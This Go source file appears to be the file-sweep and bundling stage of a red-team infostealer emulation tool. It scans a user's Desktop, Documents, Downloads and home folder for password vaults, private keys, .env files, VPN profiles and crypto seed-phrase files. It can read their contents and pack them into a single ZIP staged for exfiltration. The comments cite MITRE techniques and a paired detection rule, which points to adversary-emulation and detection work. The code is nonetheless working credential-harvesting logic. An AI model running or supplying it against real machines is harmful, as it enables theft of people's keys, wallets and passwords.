package harvest

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"io/fs"
	"path/filepath"
	"sort"
	"strings"
)

// fileSweepMax bounds the sweep so it stays cheap and quiet: at most this many
// matching files, walking at most fileSweepDepth directories deep under each
// root. Commodity stealers grab everything; a red-team emulation stays scoped.
const (
	fileSweepMax   = 200
	fileSweepDepth = 4
)

// sweepNameRe / sweepExts flag high-value document names a stealer targets:
// crypto seed phrases, password-manager vaults, key material, VPN configs.
var sweepExts = map[string]bool{
	".kdbx":   true, // KeePass vault
	".key":    true,
	".pem":    true,
	".ppk":    true, // PuTTY key
	".ovpn":   true, // OpenVPN profile
	".rdp":    true,
	".env":    true,
	".wallet": true,
}

var sweepNameHints = []string{
	"seed", "seedphrase", "mnemonic", "recovery", "recovery-phrase",
	"password", "passwords", "secret", "secrets", "credential", "backup codes",
	"wallet", "private", "id_rsa", "keystore",
}

// collectFileSweep performs the targeted "file-sweep" stage of the infostealer
// TTP emulation (T1005 / T1074.001): a scoped walk of the user's Desktop,
// Documents, Downloads (+ home root) for high-value document names/extensions
// — seed phrases, KeePass vaults, key material, VPN profiles.
//
// LOCATE + redacted by default: a match reports its path and a "N bytes"
// preview only. With Full, small text-ish files are attached (base64) so the
// grab-and-go bundle (opt.Bundle) can fold them into a single burst archive.
// Paired: detection/sigma/infostealer_filesweep_burst_archive.yml.
func collectFileSweep(ctx context.Context, opt Options) ([]Finding, error) {
	home := homeDir()
	if home == "" {
		return nil, nil
	}
	roots := []string{
		filepath.Join(home, "Desktop"),
		filepath.Join(home, "Documents"),
		filepath.Join(home, "Downloads"),
		home, // shallow pass over the home root itself
	}

	var out []Finding
	seen := map[string]bool{}
	for _, root := range roots {
		if !dirExists(root) {
			continue
		}
		_ = filepath.WalkDir(root, func(p string, d fs.DirEntry, err error) error {
			if err != nil {
				return nil
			}
			if ctx.Err() != nil {
				return ctx.Err()
			}
			if len(out) >= fileSweepMax {
				return filepath.SkipAll
			}
			if d.IsDir() {
				if depthUnder(root, p) > fileSweepDepth || skipDir(d.Name()) {
					return filepath.SkipDir
				}
				return nil
			}
			if !d.Type().IsRegular() || seen[p] {
				return nil
			}
			hint, ok := sweepMatch(d.Name())
			if !ok {
				return nil
			}
			seen[p] = true
			out = append(out, artifactFinding(CollectorFileSweep, "sensitive_file", p,
				"file-sweep hit: "+hint, false, opt))
			return nil
		})
	}
	return out, nil
}

// sweepMatch reports whether a filename looks high-value and why.
func sweepMatch(name string) (string, bool) {
	lower := strings.ToLower(name)
	if ext := filepath.Ext(lower); sweepExts[ext] {
		return "extension " + ext, true
	}
	for _, h := range sweepNameHints {
		if strings.Contains(lower, h) {
			return "name~" + h, true
		}
	}
	return "", false
}

// skipDir prunes noisy/irrelevant directories from the home-root pass so the
// sweep does not descend into caches or the very stores the other collectors
// already cover.
func skipDir(name string) bool {
	switch strings.ToLower(name) {
	case ".git", "node_modules", "library", "appdata", ".cache", ".config",
		".local", ".mozilla", "go", ".npm", ".gradle", ".m2":
		return true
	}
	return false
}

// bundleFindings implements the "burst-exfil" choreography: it packs every
// finding that carries raw bytes (Value = "base64:…") into ONE in-memory ZIP
// archive and returns a single stealer_bundle finding — the grab-and-go
// artifact a commodity stealer ships in a single outbound burst
// (T1074.001 local staging + T1560.001 archive-via-library).
//
// The bundled findings' individual Value fields are cleared: the bytes now live
// once, in the archive, modelling a single-artifact exfil rather than a
// per-file trickle. Findings keep their path/preview/detail for the operator.
// Returns the (possibly modified) findings plus the bundle finding (or nil if
// there was nothing to bundle / Full was not set).
func bundleFindings(findings []Finding) ([]Finding, *Finding) {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	names := map[string]int{}
	var manifest []string
	packed := 0

	for i := range findings {
		v := findings[i].Value
		if !strings.HasPrefix(v, "base64:") {
			continue
		}
		raw, err := base64.StdEncoding.DecodeString(strings.TrimPrefix(v, "base64:"))
		if err != nil {
			continue
		}
		entry := zipEntryName(findings[i], names)
		w, err := zw.Create(entry)
		if err != nil {
			continue
		}
		if _, err := w.Write(raw); err != nil {
			continue
		}
		findings[i].Value = "" // moved into the archive
		manifest = append(manifest, fmt.Sprintf("%s (%s)", entry, findings[i].Type))
		packed++
	}

	if packed == 0 {
		_ = zw.Close()
		return findings, nil
	}
	if err := zw.Close(); err != nil {
		return findings, nil
	}

	sort.Strings(manifest)
	b := Finding{
		Collector: CollectorFileSweep,
		Type:      "stealer_bundle",
		Preview:   fmt.Sprintf("%d artifacts, %d bytes (single-burst ZIP)", packed, buf.Len()),
		Detail:    "grab-and-go archive of all located artifacts: " + strings.Join(manifest, ", "),
		Value:     "base64:" + base64.StdEncoding.EncodeToString(buf.Bytes()),
	}
	return findings, &b
}

// zipEntryName derives a unique, path-preserving entry name for a finding.
func zipEntryName(f Finding, used map[string]int) string {
	name := f.Path
	if name == "" {
		name = f.Type
	}
	name = strings.TrimLeft(filepath.ToSlash(name), "/")
	name = strings.ReplaceAll(name, ":", "_") // Windows drive letters
	if n := used[name]; n > 0 {
		used[name] = n + 1
		ext := filepath.Ext(name)
		name = strings.TrimSuffix(name, ext) + fmt.Sprintf("_%d%s", n, ext)
	} else {
		used[name] = 1
	}
	return name
}
